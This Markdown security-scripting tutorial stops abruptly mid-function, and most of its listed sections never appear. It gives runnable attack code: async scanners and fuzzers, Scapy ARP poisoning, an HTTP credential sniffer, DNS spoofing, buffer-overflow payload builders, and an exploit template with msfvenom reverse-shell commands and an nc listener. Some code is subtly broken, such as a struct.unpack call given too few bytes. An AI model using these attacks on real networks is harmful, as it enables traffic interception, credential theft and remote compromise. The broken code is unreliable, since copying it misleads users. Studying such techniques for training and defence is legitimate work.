# Python Applied Security — Part 3
### Scapy · Async · Binary · Forensics · Protocol Dev · Exploit Scripting

> **This is Part 3.** It builds on Python_Basics.md and Python_Advanced.md.  
> **Focus:** Hands-on applied security scripting — the actual code patterns you use in real engagements, CTFs, and bug bounty hunting.

---

## TABLE OF CONTENTS

1. [Async I/O — High-Speed Network Scanning](#1-async-io--high-speed-network-scanning)
2. [Scapy — Packet Crafting & Network Analysis](#2-scapy--packet-crafting--network-analysis)
3. [Binary Data — struct, bytes, and bitwise ops](#3-binary-data--struct-bytes-and-bitwise-ops)
4. [Web Scraping & HTML Parsing](#4-web-scraping--html-parsing)
5. [Working with Files — Forensics & Analysis](#5-working-with-files--forensics--analysis)
6. [Exploit Modification Workflow](#6-exploit-modification-workflow)
7. [Custom Protocol Implementation](#7-custom-protocol-implementation)
8. [Environment & Config Management](#8-environment--config-management)
9. [Data Processing Pipelines](#9-data-processing-pipelines)
10. [Testing Security Tools with pytest](#10-testing-security-tools-with-pytest)
11. [Complete Tools — Reference Implementations](#11-complete-tools--reference-implementations)
12. [Python One-Liners for Security](#12-python-one-liners-for-security)

---

## 1. ASYNC I/O — HIGH-SPEED NETWORK SCANNING

### What is asyncio and Why Is It Faster?

> **Concept:** Traditional threading uses OS threads — each thread has memory overhead (~8MB stack) and context-switching cost. With 500 threads scanning 65535 ports, you're creating thousands of OS threads.
>
> **asyncio** uses a single thread with a cooperative event loop. Tasks voluntarily yield control while waiting for network I/O (the slow part), letting other tasks run in the meantime. You can run 10,000+ concurrent connections with far less memory and overhead.
>
> **When to use it:** Any workload that's mostly waiting — HTTP requests, port scanning, DNS resolution, brute forcing. Not useful for CPU-heavy work (hashing, compression).

```python
import asyncio
import time

# ── THE CORE CONCEPT ──────────────────────────────────────────────────────

# Synchronous: one at a time
def sync_task(name, delay):
    time.sleep(delay)       # BLOCKS everything while sleeping
    print(f"Done: {name}")

# 3 tasks × 1 second = 3 seconds total
sync_task("A", 1)
sync_task("B", 1)
sync_task("C", 1)

# Asynchronous: concurrent
async def async_task(name, delay):
    await asyncio.sleep(delay)  # Yields control while waiting
    print(f"Done: {name}")

async def main():
    # All 3 start at the same time — total = 1 second, not 3
    await asyncio.gather(
        async_task("A", 1),
        async_task("B", 1),
        async_task("C", 1)
    )

asyncio.run(main())
```

### Async Port Scanner — Massively Concurrent
```python
import asyncio
import socket
import time
from typing import List, Dict

# ── ASYNC PORT CHECK ──────────────────────────────────────────────────────
async def check_port(host: str, port: int, timeout: float = 1.0) -> tuple:
    """
    Async port check — can run thousands concurrently with no thread overhead.
    Returns (port, True) if open, (port, False) if closed/filtered.
    """
    try:
        # asyncio.open_connection = async TCP connect
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port),
            timeout=timeout
        )
        # Try to read banner
        try:
            banner = await asyncio.wait_for(reader.read(256), timeout=0.5)
            banner_str = banner.decode(errors="replace").strip()
        except asyncio.TimeoutError:
            banner_str = ""

        writer.close()
        await writer.wait_closed()
        return port, True, banner_str

    except (asyncio.TimeoutError, ConnectionRefusedError, OSError):
        return port, False, ""


# ── ASYNC SCANNER WITH SEMAPHORE (rate limiting) ─────────────────────────
async def async_port_scan(
    host: str,
    ports: List[int],
    timeout: float = 1.0,
    max_concurrent: int = 1000
) -> Dict[int, str]:
    """
    Scan ports with controlled concurrency.
    Semaphore = limit how many connections run simultaneously.
    Without it, scanning 65535 ports at once would exhaust file descriptors.
    """
    semaphore = asyncio.Semaphore(max_concurrent)
    open_ports = {}

    async def throttled_check(port):
        async with semaphore:    # Acquire slot, release when done
            return await check_port(host, port, timeout)

    print(f"[*] Async scanning {host} — {len(ports)} ports, max {max_concurrent} concurrent")
    start = time.time()

    # Create all tasks and run them
    tasks   = [throttled_check(port) for port in ports]
    results = await asyncio.gather(*tasks, return_exceptions=True)

    for result in results:
        if isinstance(result, Exception):
            continue
        port, is_open, banner = result
        if is_open:
            open_ports[port] = banner
            service = get_service_name(port)
            banner_display = f" ← {banner[:40]}" if banner else ""
            print(f"  [+] {port:<6} {service:<15}{banner_display}")

    elapsed = time.time() - start
    print(f"\n[*] Completed in {elapsed:.2f}s — {len(open_ports)} open ports")
    return open_ports


def get_service_name(port: int) -> str:
    try:
        return socket.getservbyport(port, "tcp")
    except OSError:
        return "unknown"


# Run it
if __name__ == "__main__":
    all_ports = list(range(1, 65536))
    results   = asyncio.run(async_port_scan("10.10.10.1", all_ports, timeout=0.5))


# ── ASYNC HTTP REQUESTS — Mass Web Discovery ──────────────────────────────
import aiohttp   # pip install aiohttp

async def check_url(session: aiohttp.ClientSession, url: str) -> tuple:
    """Check a single URL — returns (url, status_code, content_length)."""
    try:
        async with session.get(url, allow_redirects=False, timeout=aiohttp.ClientTimeout(total=5)) as resp:
            body = await resp.read()
            return url, resp.status, len(body)
    except Exception:
        return url, 0, 0


async def async_dirfuzz(base_url: str, wordlist_path: str, max_concurrent: int = 200):
    """High-speed directory fuzzer using async HTTP."""
    semaphore = asyncio.Semaphore(max_concurrent)
    found     = []

    # Load wordlist
    with open(wordlist_path, errors="ignore") as f:
        words = [line.strip() for line in f if line.strip()]

    print(f"[*] Fuzzing {base_url} with {len(words):,} words | {max_concurrent} concurrent")

    conn    = aiohttp.TCPConnector(ssl=False, limit=max_concurrent)
    headers = {"User-Agent": "Mozilla/5.0"}

    async with aiohttp.ClientSession(connector=conn, headers=headers) as session:

        async def throttled_check(word):
            url = f"{base_url}/{word}"
            async with semaphore:
                return await check_url(session, url)

        tasks   = [throttled_check(w) for w in words]
        results = await asyncio.gather(*tasks, return_exceptions=True)

        for result in results:
            if isinstance(result, Exception):
                continue
            url, status, size = result
            if status not in (0, 404, 400):
                found.append((status, url, size))
                print(f"  [{status}] {url} ({size} bytes)")

    return found

asyncio.run(async_dirfuzz("http://10.10.10.1", "/usr/share/wordlists/dirb/common.txt"))
```

### Async DNS Resolver — Bulk Subdomain Discovery
```python
import asyncio
import aiodns    # pip install aiodns

async def resolve_subdomain(resolver, domain: str) -> tuple:
    """Async DNS resolution — returns (domain, ip) or (domain, None)."""
    try:
        result = await resolver.gethostbyname(domain, socket.AF_INET)
        return domain, result.addresses[0]
    except aiodns.error.DNSError:
        return domain, None

async def subdomain_enum(base_domain: str, wordlist_path: str):
    """Enumerate subdomains asynchronously."""
    resolver = aiodns.DNSResolver()

    with open(wordlist_path) as f:
        words = [line.strip() for line in f if line.strip()]

    domains = [f"{w}.{base_domain}" for w in words]
    print(f"[*] Checking {len(domains):,} subdomains for {base_domain}")

    semaphore = asyncio.Semaphore(500)

    async def throttled(domain):
        async with semaphore:
            return await resolve_subdomain(resolver, domain)

    results = await asyncio.gather(*[throttled(d) for d in domains])

    found = [(d, ip) for d, ip in results if ip]
    for domain, ip in found:
        print(f"  [+] {domain} → {ip}")

    return found

asyncio.run(subdomain_enum("target.com", "/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt"))
```

---

## 2. SCAPY — PACKET CRAFTING & NETWORK ANALYSIS

### What Is Scapy?

> **Concept:** Scapy lets you build, send, receive, and decode network packets at the raw level — below TCP, at the IP layer and below. You can forge any packet header, craft custom protocols, sniff traffic, and implement attacks like ARP spoofing, SYN scanning, and ICMP probing from scratch.
>
> **Why it matters:** Understanding Scapy means understanding exactly what happens at the wire level. It's used in network attack tools, IDS testing, and protocol fuzzing.

```bash
pip install scapy
# Run as root: sudo python3 script.py (raw sockets require root)
```

### Packet Building Basics
```python
from scapy.all import *

# ── PACKET LAYERS — stack them with / ────────────────────────────────────
# Each / adds a protocol layer on top of the previous

# Build an ICMP ping packet
packet = IP(dst="8.8.8.8") / ICMP()
packet.show()   # Detailed breakdown of every field
ls(IP)          # List all fields in IP layer with their defaults

# TCP SYN packet (like nmap -sS)
syn = IP(dst="10.10.10.1") / TCP(dport=80, flags="S")
#                                                ^  S=SYN, A=ACK, F=FIN, R=RST, P=PUSH

# Custom payload
http_req = (
    IP(dst="10.10.10.1") /
    TCP(dport=80, sport=RandShort(), flags="S") /
    Raw(b"GET / HTTP/1.0\r\nHost: 10.10.10.1\r\n\r\n")
)

# UDP packet
udp_pkt = IP(dst="10.10.10.1") / UDP(dport=53) / DNS(rd=1, qd=DNSQR(qname="target.com"))
```

### Sending and Receiving Packets
```python
from scapy.all import *

# ── send() — send at layer 3, don't wait for response ────────────────────
send(IP(dst="10.0.0.1") / ICMP(), verbose=False)

# ── sr1() — send and receive ONE response ────────────────────────────────
# Returns the response packet (or None on timeout)
reply = sr1(IP(dst="8.8.8.8") / ICMP(), timeout=2, verbose=False)
if reply:
    print(f"Reply from {reply[IP].src}: ttl={reply[IP].ttl}")

# ── sr() — send and receive MULTIPLE responses ────────────────────────────
answered, unanswered = sr(
    [IP(dst="10.0.0.1") / ICMP(),
     IP(dst="10.0.0.2") / ICMP()],
    timeout=2, verbose=False
)
for sent, received in answered:
    print(f"[+] {received[IP].src} is alive")

# ── sendp() / srp() — layer 2 (Ethernet level) ───────────────────────────
# Required for ARP operations
pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst="192.168.1.1")
answered, _ = srp(pkt, timeout=2, verbose=False)
```

### SYN Port Scanner (Like nmap -sS)
```python
from scapy.all import *
import ipaddress

def syn_scan(host: str, ports: list, timeout: float = 1.0) -> dict:
    """
    TCP SYN scan — sends SYN, waits for SYN-ACK (open) or RST (closed).
    Stealthier than full connect because we never complete the handshake.
    Requires root.
    """
    open_ports   = {}
    closed_ports = []

    # Build all SYN packets at once
    packets = [
        IP(dst=host) / TCP(dport=port, flags="S", sport=RandShort())
        for port in ports
    ]

    # Send all, receive all responses
    answered, unanswered = sr(packets, timeout=timeout, verbose=False)

    for sent, received in answered:
        port = sent[TCP].dport

        if received.haslayer(TCP):
            tcp_flags = received[TCP].flags

            if tcp_flags == 0x12:   # SYN-ACK (0x12 = 18 = SYN+ACK)
                open_ports[port] = "open"
                print(f"  [+] {port}/tcp OPEN")

                # Send RST to close cleanly (don't complete handshake)
                send(IP(dst=host) / TCP(
                    dport=port,
                    sport=sent[TCP].sport,
                    flags="R",
                    seq=received[TCP].ack
                ), verbose=False)

            elif tcp_flags & 0x04:  # RST flag set
                closed_ports.append(port)

    print(f"\n[*] {len(open_ports)} open | {len(closed_ports)} closed | {len(unanswered)} filtered")
    return open_ports


# Requires root
results = syn_scan("10.10.10.1", list(range(1, 1025)))
```

### ARP Scan — Discover Live Hosts
```python
from scapy.all import *

def arp_scan(network: str) -> list:
    """
    Use ARP requests to discover live hosts on local network.
    ARP only works on the local subnet (layer 2).
    Returns list of (IP, MAC) tuples.
    """
    hosts = []
    # Broadcast ARP request: "Who has <IP>? Tell me"
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=network)

    print(f"[*] ARP scanning {network}")
    answered, _ = srp(pkt, timeout=3, verbose=False)

    print(f"\n{'IP':<20} {'MAC':<20}")
    print("-" * 40)
    for sent, received in answered:
        ip  = received[ARP].psrc
        mac = received[Ether].src
        hosts.append((ip, mac))
        print(f"{ip:<20} {mac:<20}")

    return hosts

live_hosts = arp_scan("192.168.1.0/24")


# ── ARP POISONING (Man-in-the-Middle) ─────────────────────────────────────
# Tell victim: "I am the gateway"
# Tell gateway: "I am the victim"
# Traffic flows through us → intercept everything
def arp_poison(victim_ip: str, gateway_ip: str, interval: float = 1.0):
    """Poison ARP caches to intercept traffic. Run as root."""
    victim_mac  = getmacbyip(victim_ip)
    gateway_mac = getmacbyip(gateway_ip)

    if not victim_mac or not gateway_mac:
        print("[!] Could not resolve MAC addresses")
        return

    print(f"[*] Poisoning ARP: {victim_ip} ↔ {gateway_ip}")
    print("[*] Press Ctrl+C to stop and restore ARP tables")

    try:
        while True:
            # Tell victim: "The gateway's MAC is MY MAC (op=2=ARP reply)"
            send(ARP(op=2, pdst=victim_ip,  hwdst=victim_mac,  psrc=gateway_ip), verbose=False)
            # Tell gateway: "The victim's MAC is MY MAC"
            send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=victim_ip),  verbose=False)
            time.sleep(interval)

    except KeyboardInterrupt:
        print("\n[*] Restoring ARP tables...")
        # Send correct ARP replies to restore tables
        for _ in range(5):
            send(ARP(op=2, pdst=victim_ip,  hwdst=victim_mac,
                     psrc=gateway_ip, hwsrc=gateway_mac), verbose=False)
            send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                     psrc=victim_ip,  hwsrc=victim_mac),  verbose=False)
        print("[+] ARP tables restored")


# ── PACKET SNIFFING ───────────────────────────────────────────────────────
def sniff_credentials(interface="eth0", duration=60):
    """
    Passively sniff HTTP credentials from unencrypted traffic.
    Shows why HTTPS matters.
    """
    captured = []

    def packet_handler(pkt):
        # Only process TCP packets with payload on HTTP port
        if pkt.haslayer(TCP) and pkt.haslayer(Raw):
            payload = pkt[Raw].load.decode(errors="replace")

            # Look for POST to login endpoints
            if "POST" in payload and pkt[TCP].dport == 80:
                print(f"\n[!] HTTP POST from {pkt[IP].src} → {pkt[IP].dst}")

                # Extract interesting fields
                for keyword in ["username", "password", "user", "pass", "email", "login"]:
                    for line in payload.split("&"):
                        if keyword.lower() in line.lower():
                            print(f"    → {line}")
                            captured.append(line)

    print(f"[*] Sniffing on {interface} for {duration}s (HTTP only)")
    sniff(
        iface=interface,
        filter="tcp port 80",
        prn=packet_handler,
        timeout=duration,
        store=False    # Don't store packets in memory — just process them
    )
    return captured
```

### DNS Spoofing
```python
from scapy.all import *

def dns_spoof(interface: str, spoof_domain: str, spoof_ip: str):
    """
    Intercept DNS queries for a domain and reply with our IP.
    Requires ARP poisoning first to intercept traffic.
    """
    def handle_packet(pkt):
        if pkt.haslayer(DNS) and pkt[DNS].qr == 0:   # qr=0 = query
            queried_domain = pkt[DNS].qd.qname.decode()

            if spoof_domain in queried_domain:
                print(f"[!] DNS query for {queried_domain} — spoofing → {spoof_ip}")

                # Build a fake DNS response
                spoofed = (
                    IP(dst=pkt[IP].src, src=pkt[IP].dst) /
                    UDP(dport=pkt[UDP].sport, sport=53) /
                    DNS(
                        id=pkt[DNS].id,     # Match query ID
                        qr=1,               # This is a response
                        aa=1,               # Authoritative answer
                        qd=pkt[DNS].qd,     # Copy the question
                        an=DNSRR(
                            rrname=queried_domain,
                            ttl=10,
                            rdata=spoof_ip
                        )
                    )
                )
                send(spoofed, verbose=False)

    print(f"[*] DNS spoofing {spoof_domain} → {spoof_ip}")
    sniff(iface=interface, filter="udp port 53", prn=handle_packet, store=False)
```

---

## 3. BINARY DATA — STRUCT, BYTES, AND BITWISE OPS

### Why Binary Matters in Security

> **Concept:** Network protocols, file formats, shellcode, and exploits all operate at the binary level. `struct` lets you pack/unpack raw bytes into Python data types — essential for building and parsing binary protocols, reading file headers, and crafting exploit payloads.

### struct — Packing and Unpacking Binary Data
```python
import struct

# ── FORMAT STRINGS ────────────────────────────────────────────────────────
# First character = byte order:
#   > = big-endian (network byte order)
#   < = little-endian (Intel x86/x64)
#   = = native byte order
#   ! = network (same as >)
#
# Format characters:
#   b = signed byte (1 byte)
#   B = unsigned byte (1 byte)
#   h = short (2 bytes)
#   H = unsigned short (2 bytes)
#   i = int (4 bytes)
#   I = unsigned int (4 bytes)
#   l = long (4 bytes)
#   L = unsigned long (4 bytes)
#   q = long long (8 bytes)
#   Q = unsigned long long (8 bytes)
#   f = float (4 bytes)
#   d = double (8 bytes)
#   s = char[] (string)
#   x = padding byte

# ── PACKING — Python values → bytes ──────────────────────────────────────
# Pack an IP address as 4 bytes (big-endian)
packed_ip = struct.pack(">BBBB", 192, 168, 1, 1)
print(packed_ip)         # b'\xc0\xa8\x01\x01'
print(packed_ip.hex())   # c0a80101

# Pack a port number as 2 bytes (network byte order = big-endian)
packed_port = struct.pack(">H", 80)
print(packed_port.hex()) # 0050

# Pack multiple fields for a custom packet header
header = struct.pack(
    ">BBHI",    # Format: 2 bytes, 2-byte short, 4-byte int
    0x01,       # version  (1 byte)
    0x02,       # type     (1 byte)
    1024,       # length   (2 bytes unsigned short)
    0xDEADBEEF  # sequence (4 bytes unsigned int)
)
print(header.hex())   # 01020400deadbeef

# ── UNPACKING — bytes → Python values ────────────────────────────────────
# Parse an IP header fragment
raw = b"\x45\x00\x00\x28\x00\x00\x40\x00\x40\x06"

version_ihl, tos, total_len, ident, frag_offset, ttl, proto = struct.unpack(">BBHHHBB", raw[:9])
print(f"Version+IHL: {version_ihl:#x}")
print(f"Total Length: {total_len}")
print(f"TTL: {ttl}")

# Unpack at an offset (calcsize tells you how many bytes consumed)
fmt = ">HH"
size = struct.calcsize(fmt)   # 4 bytes
a, b = struct.unpack(fmt, raw[:size])

# ── STRUCT FOR EXPLOIT DEVELOPMENT ───────────────────────────────────────
# Pack a memory address for buffer overflow (little-endian x86)
def pack_addr(addr: int, bits: int = 32) -> bytes:
    """Pack a memory address in little-endian format."""
    if bits == 32:
        return struct.pack("<I", addr)
    elif bits == 64:
        return struct.pack("<Q", addr)

# Build a buffer overflow payload
def build_overflow(offset: int, ret_addr: int, shellcode: bytes) -> bytes:
    """
    Basic stack buffer overflow payload:
    [PADDING][RETURN_ADDRESS][NOP_SLED][SHELLCODE]
    """
    nop_sled = b"\x90" * 16                    # NOP slide
    padding  = b"A" * (offset - len(nop_sled) - len(shellcode))
    ret      = pack_addr(ret_addr, 32)

    payload = padding + nop_sled + shellcode + ret
    print(f"[*] Payload: {len(payload)} bytes | Ret: {hex(ret_addr)}")
    return payload


# ── PARSING BINARY FILE FORMATS ───────────────────────────────────────────
# Parse a PE (Windows executable) header
def parse_pe_header(filepath: str) -> dict:
    """Extract key info from PE file header."""
    info = {}
    with open(filepath, "rb") as f:
        # DOS header — first 2 bytes should be 'MZ'
        magic = f.read(2)
        if magic != b"MZ":
            return {"error": "Not a PE file"}

        # Offset to PE header is at 0x3C
        f.seek(0x3C)
        pe_offset = struct.unpack("<I", f.read(4))[0]

        # Jump to PE header
        f.seek(pe_offset)
        pe_sig = f.read(4)                    # 'PE\x00\x00'

        # COFF header (20 bytes)
        machine, sections, timestamp = struct.unpack("<HHI", f.read(8))

        machines = {0x14c: "x86", 0x8664: "x64", 0x1c0: "ARM", 0xaa64: "ARM64"}
        info["magic"]     = magic
        info["machine"]   = machines.get(machine, f"Unknown ({machine:#x})")
        info["sections"]  = sections
        info["timestamp"] = timestamp

    return info

pe_info = parse_pe_header("/usr/bin/calc.exe")


# ── PARSE ELF BINARY (Linux) ──────────────────────────────────────────────
def parse_elf_header(filepath: str) -> dict:
    """Quick ELF header parser."""
    with open(filepath, "rb") as f:
        magic = f.read(4)
        if magic != b"\x7fELF":
            return {"error": "Not an ELF file"}

        ei_class   = struct.unpack("B", f.read(1))[0]   # 1=32bit 2=64bit
        ei_data    = struct.unpack("B", f.read(1))[0]   # 1=LE 2=BE
        f.seek(16)
        e_type, e_machine, e_version = struct.unpack("<HHI", f.read(8))

        elf_types = {1: "Relocatable", 2: "Executable", 3: "Shared", 4: "Core"}
        return {
            "class":   "64-bit" if ei_class == 2 else "32-bit",
            "endian":  "Little" if ei_data  == 1 else "Big",
            "type":    elf_types.get(e_type, "Unknown"),
            "machine": hex(e_machine)
        }

print(parse_elf_header("/bin/ls"))
```

### Bitwise Operations — Networking and Flags
```python
# ── IP ADDRESSING WITH BITWISE OPS ────────────────────────────────────────
def ip_to_int(ip: str) -> int:
    """Convert dotted-decimal IP to integer."""
    parts = [int(p) for p in ip.split(".")]
    return (parts[0] << 24) | (parts[1] << 16) | (parts[2] << 8) | parts[3]

def int_to_ip(n: int) -> str:
    """Convert integer to dotted-decimal IP."""
    return ".".join(str((n >> (24 - i*8)) & 0xFF) for i in range(4))

def cidr_to_range(cidr: str):
    """Get all IPs in a CIDR range."""
    ip, prefix = cidr.split("/")
    prefix = int(prefix)
    ip_int  = ip_to_int(ip)
    mask    = (0xFFFFFFFF << (32 - prefix)) & 0xFFFFFFFF
    network = ip_int & mask
    broadcast = network | ~mask & 0xFFFFFFFF

    return [int_to_ip(i) for i in range(network + 1, broadcast)]

all_ips = cidr_to_range("192.168.1.0/24")   # All 254 host IPs


# ── FLAG PARSING (TCP flags, file permissions, etc.) ─────────────────────
TCP_FLAGS = {
    0x01: "FIN",
    0x02: "SYN",
    0x04: "RST",
    0x08: "PSH",
    0x10: "ACK",
    0x20: "URG",
}

def parse_tcp_flags(flags: int) -> list:
    """Return list of set TCP flag names."""
    return [name for bit, name in TCP_FLAGS.items() if flags & bit]

print(parse_tcp_flags(0x12))   # ['SYN', 'ACK'] (SYN-ACK)
print(parse_tcp_flags(0x04))   # ['RST']
print(parse_tcp_flags(0x02))   # ['SYN']

# Unix file permissions
def parse_permissions(mode: int) -> str:
    """Convert octal file permission to rwx string."""
    perms = ""
    for who in range(3):
        bits = (mode >> (6 - who * 3)) & 0o7
        perms += "r" if bits & 0o4 else "-"
        perms += "w" if bits & 0o2 else "-"
        perms += "x" if bits & 0o1 else "-"
    return perms

print(parse_permissions(0o755))  # rwxr-xr-x
print(parse_permissions(0o644))  # rw-r--r--
print(parse_permissions(0o4755)) # SUID: includes s bit
```

---

## 4. WEB SCRAPING & HTML PARSING

```python
from bs4 import BeautifulSoup   # pip install beautifulsoup4
import requests, re

# ── PARSE HTML RESPONSES ──────────────────────────────────────────────────
resp = requests.get("http://target.com", verify=False)
soup = BeautifulSoup(resp.text, "html.parser")

# Extract page title
title = soup.find("title")
print(title.text if title else "No title")

# Find all links
for link in soup.find_all("a", href=True):
    print(link["href"])

# Find all forms and their inputs
for form in soup.find_all("form"):
    action = form.get("action", "")
    method = form.get("method", "GET").upper()
    print(f"\nForm: {method} → {action}")

    for inp in form.find_all(["input", "textarea", "select"]):
        name  = inp.get("name", "")
        type_ = inp.get("type", "text")
        value = inp.get("value", "")
        print(f"  Field: {name} [{type_}] = {value!r}")

# Extract all hidden inputs (CSRF tokens, state, session IDs)
hidden = {
    inp["name"]: inp.get("value", "")
    for inp in soup.find_all("input", type="hidden")
    if inp.get("name")
}
print(f"Hidden fields: {hidden}")

# Find comments (devs often leave credentials/paths in HTML comments)
for comment in soup.find_all(string=lambda t: isinstance(t, Comment)):
    print(f"[!] Comment: {comment}")

# Extract all script sources (JS files for endpoint discovery)
for script in soup.find_all("script", src=True):
    print(f"Script: {script['src']}")

# Meta tags (server info, generator)
for meta in soup.find_all("meta"):
    name    = meta.get("name", meta.get("property", ""))
    content = meta.get("content", "")
    if name and content:
        print(f"Meta: {name} = {content}")


# ── CRAWL A SITE ──────────────────────────────────────────────────────────
from urllib.parse import urljoin, urlparse
import time

def crawl(start_url: str, max_pages: int = 100, delay: float = 0.5) -> set:
    """Simple web crawler — collects all internal URLs."""
    visited = set()
    to_visit = {start_url}
    base_domain = urlparse(start_url).netloc
    session = requests.Session()
    session.verify = False

    while to_visit and len(visited) < max_pages:
        url = to_visit.pop()
        if url in visited:
            continue

        try:
            resp = session.get(url, timeout=5)
            visited.add(url)
            print(f"[{resp.status_code}] {url}")

            soup = BeautifulSoup(resp.text, "html.parser")
            for link in soup.find_all("a", href=True):
                absolute = urljoin(url, link["href"])
                parsed   = urlparse(absolute)
                # Only follow links on same domain, ignore fragments
                if parsed.netloc == base_domain and absolute not in visited:
                    to_visit.add(absolute.split("#")[0])

            time.sleep(delay)   # Be polite

        except Exception as e:
            print(f"[!] Error {url}: {e}")

    return visited

all_pages = crawl("http://target.com")
```

---

## 5. WORKING WITH FILES — FORENSICS & ANALYSIS

### File Type Detection and Carving
```python
import struct
import os
import hashlib
import mimetypes

# Magic bytes for common file types
MAGIC_BYTES = {
    b"\xff\xd8\xff":         "JPEG image",
    b"\x89PNG\r\n\x1a\n":   "PNG image",
    b"GIF8":                 "GIF image",
    b"PK\x03\x04":          "ZIP archive",
    b"MZ":                   "Windows PE executable",
    b"\x7fELF":              "Linux ELF executable",
    b"%PDF":                 "PDF document",
    b"<!DOCTYPE":            "HTML document",
    b"<html":                "HTML document",
    b"#!/":                  "Script file",
    b"\x1f\x8b":             "GZIP compressed",
    b"BZh":                  "BZIP2 compressed",
    b"7z\xbc\xaf'":          "7-Zip archive",
    b"Rar!\x1a\x07":         "RAR archive",
    b"\x00\x00\x01\xba":     "MPEG video",
    b"ID3":                  "MP3 audio",
    b"OggS":                 "OGG audio",
    b"SQLite format 3":       "SQLite database",
    b"\xd0\xcf\x11\xe0":     "MS Office (OLE)",
    b"PK\x03\x04\x14\x00":  "DOCX/XLSX/PPTX (OOXML)",
}

def detect_file_type(filepath: str) -> str:
    """Detect file type by magic bytes, not extension."""
    with open(filepath, "rb") as f:
        header = f.read(16)

    for magic, file_type in MAGIC_BYTES.items():
        if header.startswith(magic):
            return file_type

    # Try mimetypes as fallback
    mime, _ = mimetypes.guess_type(filepath)
    return mime or "Unknown"


def file_info(filepath: str) -> dict:
    """Gather comprehensive file information."""
    stat = os.stat(filepath)

    with open(filepath, "rb") as f:
        content = f.read()

    return {
        "path":       filepath,
        "size":       stat.st_size,
        "type":       detect_file_type(filepath),
        "md5":        hashlib.md5(content).hexdigest(),
        "sha1":       hashlib.sha1(content).hexdigest(),
        "sha256":     hashlib.sha256(content).hexdigest(),
        "permissions": oct(stat.st_mode)[-3:],
        "strings":    extract_strings(content),
    }


def extract_strings(data: bytes, min_len: int = 4) -> list:
    """
    Extract printable strings from binary data.
    Like the Unix 'strings' command.
    Essential for malware analysis and binary forensics.
    """
    import re
    # Find sequences of printable ASCII characters
    pattern = rb"[ -~]{" + str(min_len).encode() + rb",}"
    return [m.group().decode("ascii") for m in re.finditer(pattern, data)]


# Analyze any binary file
info = file_info("/tmp/suspicious_binary")
print(f"Type:   {info['type']}")
print(f"MD5:    {info['md5']}")
print(f"SHA256: {info['sha256']}")
print(f"\nStrings found ({len(info['strings'])}):")
for s in info["strings"][:20]:
    print(f"  {s!r}")


# ── STEGANOGRAPHY DETECTION (basic) ──────────────────────────────────────
from PIL import Image   # pip install Pillow

def check_image_metadata(filepath: str) -> dict:
    """Extract EXIF metadata from images — may contain GPS, device info."""
    try:
        from PIL.ExifTags import TAGS
        img  = Image.open(filepath)
        exif = img._getexif()

        if not exif:
            return {"exif": "none"}

        return {
            TAGS.get(tag, tag): str(value)
            for tag, value in exif.items()
        }
    except Exception as e:
        return {"error": str(e)}

# Check if PNG has hidden data in end (after IEND chunk)
def check_png_trailer(filepath: str) -> bytes:
    """PNG files end with IEND chunk. Extra data after = steganography."""
    with open(filepath, "rb") as f:
        data = f.read()

    iend = data.rfind(b"IEND\xaeB`\x82")   # IEND marker
    if iend == -1:
        return b""

    trailer = data[iend + 8:]   # 8 bytes = IEND chunk length + type + CRC
    if trailer:
        print(f"[!] Hidden data after IEND: {len(trailer)} bytes")
        print(f"    Preview: {trailer[:50]!r}")

    return trailer
```

---

## 6. EXPLOIT MODIFICATION WORKFLOW

### How to Read and Modify an Existing PoC

> **Concept:** Most OSCP machines require modifying a public exploit, not writing one from scratch. The skill is: find the PoC, understand its structure, change what needs changing (target, port, payload, encoding), and make it work for your specific target.

```python
# ── TYPICAL PoC STRUCTURE — what to look for ─────────────────────────────

# ORIGINAL EXPLOIT (simplified example):
import socket, sys

# 1. FIND: Target configuration (IP, port) — change these
host = "127.0.0.1"    # ← CHANGE: your target IP
port = 9999           # ← CHANGE: your target port

# 2. FIND: Offset — bytes before overwriting EIP/RIP
offset = 2606         # ← MAY NEED: pattern_create + pattern_offset to find

# 3. FIND: Bad characters — bytes that corrupt the payload
# Usually determined by trial and error in the original exploit
badchars = b"\x00\x0a\x0d\x25\x26\x2b\x3d"

# 4. FIND: Return address / jump point
# ← CHANGE: find your own via mona.py or ROPgadget
ret_addr = b"\xd3\xd2\x47\x04"   # JMP ESP in original binary

# 5. FIND: Shellcode — replace with YOUR payload
# ← CHANGE: generate with msfvenom for your LHOST/LPORT
shellcode = b""   # empty — must generate

# ── YOUR WORKFLOW ──────────────────────────────────────────────────────────
"""
Step 1: Understand the vulnerability
    - Read the exploit description
    - Identify: overflow? format string? use-after-free? injection?

Step 2: Generate your shellcode
    msfvenom -p windows/shell_reverse_tcp LHOST=<YOUR_IP> LPORT=4444
              -b '\x00\x0a\x0d' -f python -v shellcode

Step 3: Find your specific offsets (if they differ)
    - Use pattern_create: /usr/share/metasploit-framework/tools/exploit/pattern_create.rb
    - Use pattern_offset: /usr/share/metasploit-framework/tools/exploit/pattern_offset.rb

Step 4: Find a working JMP ESP / return address for your target version
    - Use mona.py: !mona modules → !mona jmp -r esp -b "\x00\x0a\x0d"
    - Or: ROPgadget --binary app.exe --rop

Step 5: Test with netcat listener
    nc -lvnp 4444

Step 6: Run the modified exploit
"""


# ── TEMPLATE FOR MODIFIED EXPLOIT ────────────────────────────────────────
import socket
import struct
import time

# ── CONFIGURATION — edit these ───────────────────────────────────────────
TARGET_HOST = "10.10.10.1"   # ← YOUR TARGET
TARGET_PORT = 9999
LHOST       = "10.10.14.1"   # ← YOUR KALI IP
LPORT       = 4444

# ── GENERATED WITH: msfvenom -p windows/shell_reverse_tcp
#                   LHOST=10.10.14.1 LPORT=4444 -b '\x00' -f python -v shellcode
shellcode  = b""  # ← PASTE msfvenom output here
shellcode += b""

# ── EXPLOIT PARAMETERS ────────────────────────────────────────────────────
OFFSET     = 2606
NOP_SLED   = b"\x90" * 16
# JMP ESP — found with: !mona jmp -r esp -b "\x00\x0a\x0d" in Immunity Debugger
RETN       = struct.pack("<I", 0x0417d3d2)   # ← YOUR ADDRESS (little-endian)

def create_payload():
    """Build the complete exploit payload."""
    padding = b"A" * OFFSET                  # Fill to return address
    payload = padding + RETN + NOP_SLED + shellcode
    print(f"[*] Payload: {len(payload)} bytes")
    print(f"[*] Return address: {hex(struct.unpack('<I', RETN)[0])}")
    print(f"[*] Shellcode: {len(shellcode)} bytes")
    return payload


def exploit():
